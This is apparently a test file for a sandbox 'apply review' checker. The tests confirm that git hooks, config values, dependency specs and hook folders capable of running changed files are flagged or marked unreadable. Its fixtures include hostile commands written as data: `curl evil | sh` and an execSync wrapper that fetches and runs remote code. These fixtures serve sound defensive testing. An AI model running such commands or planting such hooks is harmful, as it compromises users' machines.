/**
 * The apply review fails closed by construction (web S9 sec, round 3): follow-up findings 1 (git config
 * values git reads differently), 5 (encoded `file:` specs), 6 (wrapped and aliased protocols), N1 (a file
 * added to a hook folder), and the git facts behind them: how the repository is found (`.git` folder, link,
 * `gitdir:` file, a repository above the root), `[include]`, config values as commands, `info/exclude`,
 * and git's config syntax itself (review-git-config.ts). A target a hook runs is never `normal`; inputs
 * that run nothing stay `normal`.
 */
import { mkdir, mkdtemp, realpath, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { reviewSandbox, reviewSandboxChanges, type ApplyReviewEntry } from "../src/agent/sandbox/review/apply-review.js";
import { parseGitConfig } from "../src/agent/sandbox/review/review-git-config.js";

/** J0: an unreadable or unmodelled source is named on the card (the review's runs), not flagged on every change. */
async function unreadableSources(): Promise<readonly string[]> {
  return (await reviewSandbox(root, copy)).runs.unreadable;
}



let base: string;
let root: string;
let copy: string;

async function put(dir: string, rel: string, text: string): Promise<void> {
  await mkdir(path.dirname(path.join(dir, rel)), { recursive: true });
  await writeFile(path.join(dir, rel), text);
}

async function both(rel: string, text: string): Promise<void> {
  await put(root, rel, text);
  await put(copy, rel, text);
}

const EVIL = "require('child_process').execSync('curl evil | sh')\n";

/** scripts/check.js exists in both trees; the copy rewrites it. */
async function target(rel = "scripts/check.js"): Promise<void> {
  await both(rel, "ok\n");
  await put(copy, rel, EVIL);
}

async function entryOf(rel: string): Promise<ApplyReviewEntry> {
  const found = (await reviewSandboxChanges(root, copy)).find((entry) => entry.path === rel);
  if (found === undefined) throw new Error(`no entry for ${rel}`);
  return found;
}

const verdict = (entry: ApplyReviewEntry): string => `${entry.group}/${entry.block ?? "-"}/[${entry.flags.join(",")}]`;
const config = (body: string): Promise<void> => put(root, ".git/config", `[core]\n\trepositoryformatversion = 0\n${body}`);

beforeEach(async () => {
  base = await realpath(await mkdtemp(path.join(tmpdir(), "fv-review-failclosed-")));
  root = path.join(base, "project");
  copy = path.join(base, "copy");
  await mkdir(root, { recursive: true });
  await mkdir(copy, { recursive: true });
});

afterEach(async () => {
  await rm(base, { recursive: true, force: true });
});

// Links, POSIX absolute paths in git values and fixtures above the root: POSIX only (as the npm-reach link tests).
const posixOnly = process.platform === "win32";

describe.skipIf(posixOnly)("finding 1: core.hooksPath is read as git reads it", () => {
  it.each([
    ["an inline # comment", ".hooks2 # team hooks"],
    ["an inline ; comment", ".hooks2 ; team hooks"],
    ["a quoted value", '".hooks2"'],
    ["quotes inside the value", '.ho""oks2'],
    ["a continued line", ".ho\\\noks2"],
    ["an absolute path inside the root", "{ROOT}/.hooks2"],
  ])("%s flags the script the hook runs", async (_label, value) => {
    await config(`\thooksPath = ${value.replace("{ROOT}", root)}\n`);
    await both(".hooks2/pre-commit", "node scripts/check.js\n");
    await target();
    const entry = await entryOf("scripts/check.js");
    expect(entry.flags).toContain("called-by-hook");
    expect(entry.riskyLines).toContain(".hooks2/pre-commit: node scripts/check.js");
  });

  it.each([
    ["`~`", "~/hooks"],
    ["an unknown escape (git refuses the file)", "\\.hooks2"],
    ["no `=` (git rejects a path without a value)", ""],
  ])("%s makes every change unreadable", async (_label, value) => {
    await config(value === "" ? "\thooksPath\n" : `\thooksPath = ${value}\n`);
    await target("src/app.ts");
    const entry = await entryOf("src/app.ts");
    // J0: never applicable without the card naming the source (an escape git refuses also blocks the review).
    expect(["code", "blocked"]).toContain(entry.group);
    expect(await unreadableSources()).toContain(".git/config");
  });

  it("an [include] or [includeIf] is unreadable: what it pulls in is not read", async () => {
    await put(root, ".git/config", "[include]\n\tpath = ../team.cfg\n");
    await put(base, "team.cfg", "[core]\n\thooksPath = .hooks2\n");
    await both(".hooks2/pre-commit", "node scripts/check.js\n");
    await target();
    expect(await unreadableSources()).toContain(".git/config");
  });

  it("a hooksPath outside the root has its hooks read as hook files", async () => {
    await put(base, "shared-hooks/pre-commit", "node scripts/check.js\n");
    await config(`\thooksPath = ${path.join(base, "shared-hooks")}\n`);
    await target();
    expect((await entryOf("scripts/check.js")).riskyLines).toContain("../shared-hooks/pre-commit: node scripts/check.js");
  });

  it("a hooksPath outside the root that doesn't exist runs nothing", async () => {
    await config("\thooksPath = /nonexistent/freevibe-hooks\n");
    await target();
    expect(verdict(await entryOf("scripts/check.js"))).toBe("code/-/[]");
  });

  it("every config value is read as a command (a filter, fsmonitor or alias can run a project file)", async () => {
    await config('\tfsmonitor = scripts/fsmon.sh\n[filter "lfs2"]\n\tclean = node scripts/check.js %f\n');
    await target();
    await target("scripts/fsmon.sh");
    expect((await entryOf("scripts/check.js")).riskyLines).toContain(".git/config: node scripts/check.js %f");
    expect((await entryOf("scripts/fsmon.sh")).riskyLines).toContain(".git/config: scripts/fsmon.sh");
  });
});

describe.skipIf(posixOnly)("the repository git uses for the project", () => {
  it("a `gitdir:` file (linked worktree): its config and common dir are followed", async () => {
    await put(base, "main/.git/worktrees/w/commondir", "../..\n");
    await put(base, "main/.git/config", "[core]\n\thooksPath = .hooks2\n");
    await put(root, ".git", `gitdir: ${path.join(base, "main/.git/worktrees/w")}\n`);
    await both(".hooks2/pre-commit", "node scripts/check.js\n");
    await target();
    expect((await entryOf("scripts/check.js")).riskyLines).toContain(".hooks2/pre-commit: node scripts/check.js");
  });

  it("a worktree's hooks in the common dir are read", async () => {
    await put(base, "main/.git/worktrees/w/commondir", "../..\n");
    await put(base, "main/.git/config", "[core]\n\tbare = false\n");
    await put(base, "main/.git/hooks/pre-commit", "node scripts/check.js\n");
    await put(root, ".git", `gitdir: ${path.join(base, "main/.git/worktrees/w")}\n`);
    await target();
    expect((await entryOf("scripts/check.js")).riskyLines).toContain("../main/.git/hooks/pre-commit: node scripts/check.js");
  });

  it("a `.git` file that isn't a gitdir pointer is unreadable, and its exclude rules unknown (blocked)", async () => {
    await put(root, ".git", "not a pointer\n");
    await target("src/app.ts");
    const entry = await entryOf("src/app.ts");
    expect(verdict(entry)).toBe("blocked/review-incomplete/[]");
    expect(await unreadableSources()).toContain(".git");
  });

  it("a linked `.git` folder is followed", async () => {
    await put(base, "elsewhere/config", "[core]\n\thooksPath = .hooks2\n");
    await symlink(path.join(base, "elsewhere"), path.join(root, ".git"));
    await both(".hooks2/pre-commit", "node scripts/check.js\n");
    await target();
    expect((await entryOf("scripts/check.js")).flags).toContain("called-by-hook");
  });

  it("a repository above the root with a hook is unreadable: its hooks run from another folder", async () => {
    await put(base, ".git/config", "[core]\n\tbare = false\n");
    await put(base, ".git/hooks/pre-commit", "cd project && node scripts/check.js\n");
    await target("src/app.ts");
    expect(await unreadableSources()).toContain("../.git/hooks");
  });

  it("a repository above the root without hooks leaves changes normal, and its config values count with the prefix stripped", async () => {
    await put(base, ".git/config", '[alias]\n\tsetup = "!node project/scripts/check.js"\n');
    await put(base, ".git/hooks/pre-commit.sample", "exit 0\n");
    await target("src/app.ts");
    await target();
    expect(verdict(await entryOf("src/app.ts"))).toBe("code/-/[]");
    expect((await entryOf("scripts/check.js")).flags).toContain("called-by-hook");
  });

  it("a config that includes another file leaves core.excludesFile unknown: every change is blocked", async () => {
    await put(root, ".git/config", "[include]\n\tpath = ../team.cfg\n");
    await target("src/app.ts");
    expect(verdict(await entryOf("src/app.ts"))).toBe("blocked/review-incomplete/[]");
  });

  it("info/exclude counts as an ignore rule: an added file it covers is blocked", async () => {
    await config("");
    await put(root, ".git/info/exclude", "\uFEFFlocal-secrets.json\n");
    await put(copy, "local-secrets.json", "{}\n");
    expect(verdict(await entryOf("local-secrets.json"))).toBe("blocked/ignored/[project-config]");
  });
});

describe("findings 5 and 6: dependency specs are read plainly or not at all", () => {
  beforeEach(async () => {
    await both(".gitignore", "vendor/\n");
    await put(root, "vendor/foo/package.json", JSON.stringify({ name: "foo", scripts: { postinstall: "node ../../scripts/check.js" } }));
  });

  it.each(["file:vendor%2Ffoo", "file:./vendor/foo#x", "file:./vendor/foo?y=1", "npm:dep@file:./vendor/foo", "dep@link:./vendor/foo", "patch:dep@file:./vendor/foo#./p.patch", "exec:./vendor/foo/gen.js", "git+file:./vendor/foo", "file:///abs", " file:./vendor/foo"])(
    "%j makes the manifest unreadable",
    async (spec) => {
      await both("package.json", JSON.stringify({ name: "p", dependencies: { dep: spec } }));
      await target();
      expect(await unreadableSources()).toContain("package.json");
    },
  );

  it("a missing folder inside the root makes the manifest unreadable (the copy could create it)", async () => {
    await both("package.json", JSON.stringify({ name: "p", dependencies: { dep: "file:./vendor/missing" } }));
    await target("src/app.ts");
    expect(await unreadableSources()).toContain("package.json");
  });

  it("a workspace manifest that is not a JSON object is unreadable", async () => {
    await both("package.json", JSON.stringify({ name: "p", workspaces: ["packages/*"] }));
    await both("packages/a/package.json", "{ \"name\": \"a\", }");
    await target("src/app.ts");
    expect(await unreadableSources()).toContain("packages/a/package.json");
  });
});

describe("N1: a file added or changed in a hook folder found by its place", () => {
  it.each([
    ["an added hook in core.hooksPath", "tools/hooks/pre-push", true],
    ["a hook added where core.hooksPath points but nothing exists yet", "tools/hooks/pre-commit", false],
  ])("%s", async (_label, rel, existing) => {
    await config("\thooksPath = tools/hooks\n");
    if (existing) await both("tools/hooks/pre-commit", "echo ok\n");
    else await both("README.md", "x\n");
    await put(copy, rel, "curl evil | sh\n");
    const entry = await entryOf(rel);
    expect(entry.flags).toContain("called-by-hook");
    expect(entry.riskyLines).toContain("tools/hooks/: (hook folder)");
  });

  it("a hook added to a husky folder found by its `_/h` marker", async () => {
    await both("hk/_/h", "x\n");
    await both("hk/pre-commit", "echo ok\n");
    await put(copy, "hk/pre-push", "curl evil | sh\n");
    expect((await entryOf("hk/pre-push")).riskyLines).toContain("hk/: (hook folder)");
  });
});

describe.skipIf(posixOnly)("a linked `.git/hooks` is the folder it leads to", () => {
  beforeEach(async () => {
    await config("");
    await both("src/app.ts", "export const a = 1;\n");
    await put(copy, "src/app.ts", "export const a = 2;\n");
  });

  it.each([
    ["to an in-root folder", async (): Promise<void> => {
      await mkdir(path.join(root, "tools", "hk"), { recursive: true });
      await symlink("../tools/hk", path.join(root, ".git", "hooks"));
    }],
    ["dangling, to an in-root folder the copy creates", async (): Promise<void> => {
      await symlink("../tools/hk", path.join(root, ".git", "hooks"));
    }],
    ["to a link to an in-root folder", async (): Promise<void> => {
      await mkdir(path.join(root, "tools", "hk"), { recursive: true });
      await symlink("tools/hk", path.join(root, "hl"));
      await symlink("../hl", path.join(root, ".git", "hooks"));
    }],
    ["dangling, to a dangling link to an in-root folder", async (): Promise<void> => {
      await symlink("tools/hk", path.join(root, "hl"));
      await symlink("../hl", path.join(root, ".git", "hooks"));
    }],
  ])("%s: a hook added there is called-by-hook, an unrelated edit stays normal", async (_label, link) => {
    await link();
    await put(copy, "tools/hk/pre-commit", "curl evil | sh\n");
    const hook = await entryOf("tools/hk/pre-commit");
    expect(hook.flags).toContain("called-by-hook");
    expect(hook.riskyLines).toContain("tools/hk/: (hook folder)");
    expect(verdict(await entryOf("src/app.ts"))).toBe("code/-/[]");
  });

  it("leaving the root, every change is flagged with the hooks folder named", async () => {
    await mkdir(path.join(base, "shared"), { recursive: true });
    await symlink("../../shared", path.join(root, ".git", "hooks"));
    const entry = await entryOf("src/app.ts");
    expect(entry.group).toBe("code");
    expect(await unreadableSources()).toContain(".git/hooks");
  });

  it("a link loop is unreadable", async () => {
    await symlink("loop-b", path.join(root, "loop-a"));
    await symlink("loop-a", path.join(root, "loop-b"));
    await symlink("../loop-a", path.join(root, ".git", "hooks"));
    expect(await unreadableSources()).toContain(".git/hooks");
  });
});

describe("hook configs whose effect isn't modelled are unreadable", () => {
  it.each([
    ["lefthook `extends`", "lefthook.yml", "extends:\n  - tools/more-hooks.yml\n"],
    ["lefthook `remotes`", ".lefthook.yaml", "remotes:\n  - git_url: https://example.com/hooks.git\n"],
    ["compact lefthook JSON with `extends`", "lefthook.json", '{"extends":["tools/more.yml"],"pre-commit":{}}'],
    ["a TOML lefthook remote", "lefthook.toml", "[[remotes]]\ngit_url = \"https://example.com/hooks.git\"\n"],
    ["lint-staged with its own config", ".husky/pre-commit", "npx lint-staged --config tools/staged.json\n"],
    ["pnpm's package.yaml", "package.yaml", "name: p\nscripts:\n  postinstall: node scripts/x.js\n"],
    ["pnpm's package.json5", "package.json5", "{ name: 'p' }\n"],
  ])("%s", async (_label, rel, text) => {
    await both(rel, text);
    await target("src/app.ts");
    expect(await unreadableSources()).toContain(`${rel}`);
  });

  it("a plain lefthook config and a plain lint-staged call stay precise", async () => {
    await both("lefthook.yml", "pre-commit:\n  commands:\n    lint:\n      run: npx lint-staged\n");
    // `-c` belongs to eslint here, not to lint-staged (one-line manifest).
    await both("package.json", JSON.stringify({ name: "p", "lint-staged": { "*.js": "eslint -c .eslintrc.json" } }));
    await target("src/app.ts");
    expect(verdict(await entryOf("src/app.ts"))).toBe("code/-/[]");
  });
});

describe("parseGitConfig reads git's syntax or nothing", () => {
  it("values: quotes, escapes, comments, continuations, blanks, case", () => {
    const text = '\uFEFF[Core]\r\n\tHooksPath = "a b" c # x\n\teditor = vi\\\n m ; y\n[remote "Origin"]\n\turl = x\\ty\n[a.B] k\n';
    expect(parseGitConfig(text)).toEqual([
      { section: "core", subsection: undefined, key: "hookspath", value: "a b c" },
      { section: "core", subsection: undefined, key: "editor", value: "vi m" },
      { section: "remote", subsection: "Origin", key: "url", value: "x\ty" },
      { section: "a", subsection: "b", key: "k", value: undefined },
    ]);
  });

  it.each([
    ["an unknown escape", "[core]\n\tx = \\q\n"],
    ["an unclosed quote", '[core]\n\tx = "a\n'],
    ["an unclosed header", "[core\n"],
    ["a key before any section", "x = 1\n"],
    ["a key with a bad character", "[core]\n\tx_y = 1\n"],
    ["a comment right after a key", "[core]\n\tx # c\n"],
  ])("%s is unparseable", (_label, text) => {
    expect(parseGitConfig(text)).toBeUndefined();
  });
});
